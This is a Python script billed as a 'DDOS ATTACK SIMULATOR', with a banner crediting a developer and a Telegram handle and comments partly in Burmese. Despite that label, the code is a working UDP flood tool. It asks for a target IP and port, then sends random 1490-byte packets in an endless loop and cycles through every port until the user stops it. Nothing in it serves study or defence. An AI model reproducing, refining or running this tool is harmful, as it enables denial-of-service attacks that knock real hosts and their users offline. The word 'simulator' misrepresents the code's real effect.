import sys
import os
import time
import socket
import random

# ANSI Color Codes
GREEN = "\033[92m"
RED = "\033[91m"
BLUE = "\033[94m"
CYAN = "\033[96m"
YELLOW = "\033[93m"
BOLD = "\033[1m"
RESET = "\033[0m"

# Socket setup (UDP)
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
packet_bytes = random._urandom(1490)

def start_attack():
    os.system("clear")
    
    # ပိုလန်းတဲ့ Banner Design
    print(f"{CYAN}{BOLD}========================================={RESET}")
    print(f"{GREEN}{BOLD}      ⚡ DDOS ATTACK SIMULATOR ⚡        {RESET}")
    print(f"{CYAN}  Developer   : Dark_Nova                      {RESET}")
    print(f"{CYAN}  Telegram   : @Nexon_X0   {RESET}")
    print(f"{CYAN}{BOLD}========================================={RESET}\n")

    try:
        ip = input(f"{YELLOW}[+] Enter Target IP: {RESET}")
        if not ip:
            print(f"{RED}[!] IP Address မဖြည့်ရသေးပါ{RESET}")
            return
            
        port_input = input(f"{YELLOW}[+] Enter Target Port (Default 80): {RESET}")
        port = int(port_input) if port_input else 80
    except ValueError:
        print(f"\n{RED}[!] Port Number အမှားဖြစ်နေပါတယ်!{RESET}")
        return
    except KeyboardInterrupt:
        print(f"\n\n{RED}[!] Cancelled by user.{RESET}")
        sys.exit()

    os.system("clear")
    print(f"{BLUE}[*] Initializing Attack Vectors...{RESET}\n")
    
    # Progress Bar Animation အရောင်စုံနဲ့
    progress = [
        f"{RED}[💥                  ] 10%{RESET}", 
        f"{YELLOW}[🔥💥                ] 35%{RESET}", 
        f"{CYAN}[🔥🔥💥              ] 60%{RESET}", 
        f"{BLUE}[🔥🔥🔥🔥💥          ] 85%{RESET}", 
        f"{GREEN}[🔥🔥🔥🔥🔥🔥🔥🔥🔥🔥] 100%{RESET}"
    ]
    
    for p in progress:
        print(f"\r{p}", end="")
        time.sleep(0.4)
    
    print(f"\n\n{GREEN}{BOLD}[✓] ATTACK LAUNCHED SUCCESSFUL!{RESET}")
    print(f"{RED}{BOLD}[!] Press Ctrl + C to STOP the attack.{RESET}\n")
    time.sleep(1.5)

    sent = 0
    current_port = port

    try:
        while True:
            sock.sendto(packet_bytes, (ip, current_port))
            sent += 1
            
            # Packet ပို့နေတာကို အရောင်နဲ့ လှလှပပပြသခြင်း
            print(f"{GREEN}[+] {sent} Packets Sent {RESET}--> {CYAN}Target: {ip}{RESET} | {YELLOW}Port: {current_port}{RESET}")
            
            # Port Rotation Logic
            current_port += 1
            if current_port > 65535:
                current_port = 1
                
    except KeyboardInterrupt:
        print(f"\n\n{RED}{BOLD}[!] ATTACK HALTED BY USER.{RESET}")
        print(f"{YELLOW}[*] Total Packets Dispatched: {sent}{RESET}\n")
        sys.exit()
    except socket.error as e:
        print(f"\n{RED}[!] Network Error Encountered: {e}{RESET}")
        sys.exit()

if __name__ == "__main__":
    start_attack()
